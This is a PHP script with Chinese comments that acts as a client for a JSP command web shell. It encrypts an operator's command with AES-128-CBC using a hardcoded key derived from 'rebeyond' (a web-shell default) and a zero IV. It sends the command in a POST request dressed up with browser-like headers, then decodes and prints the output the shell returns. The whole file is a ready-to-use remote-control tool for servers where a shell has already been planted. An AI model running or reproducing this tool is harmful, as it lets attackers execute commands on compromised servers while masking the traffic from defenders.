<?php
require_once __DIR__ . '/../traffic/browser_headers.php';
// c5 JSP 命令壳客户端：POST body = base64(AES-128-CBC(key,零IV,PKCS7)(命令))，响应 = base64(命令输出)
// 用法: php c5_send.php <url> <命令>
if ($argc < 3) { fwrite(STDERR, "用法: php c5_send.php <url> <命令>\n"); exit(1); }
list(, $url, $cmd) = $argv;
$key = substr(md5("rebeyond"), 0, 16);
$ziv = str_repeat(chr(0), 16);
$body = base64_encode(openssl_encrypt($cmd, "AES-128-CBC", $key, OPENSSL_RAW_DATA, $ziv));
$ctx = stream_context_create(array("http" => array(
    "method" => "POST",
    "header" => implode("\r\n", browser_headers("xhr", $url, "application/x-www-form-urlencoded; charset=UTF-8")) . "\r\n",
    "content" => $body,
    "timeout" => 20,
    "ignore_errors" => true,
)));
$resp = @file_get_contents($url, false, $ctx);
if ($resp === false) { echo "[FAIL] 无响应\n"; exit(1); }
$out = base64_decode($resp, true);
if ($out === false) { echo "[RAW] " . var_export($resp, true) . "\n"; exit(0); }
echo "CMD: " . $cmd . "\n---\n" . $out . "\n";
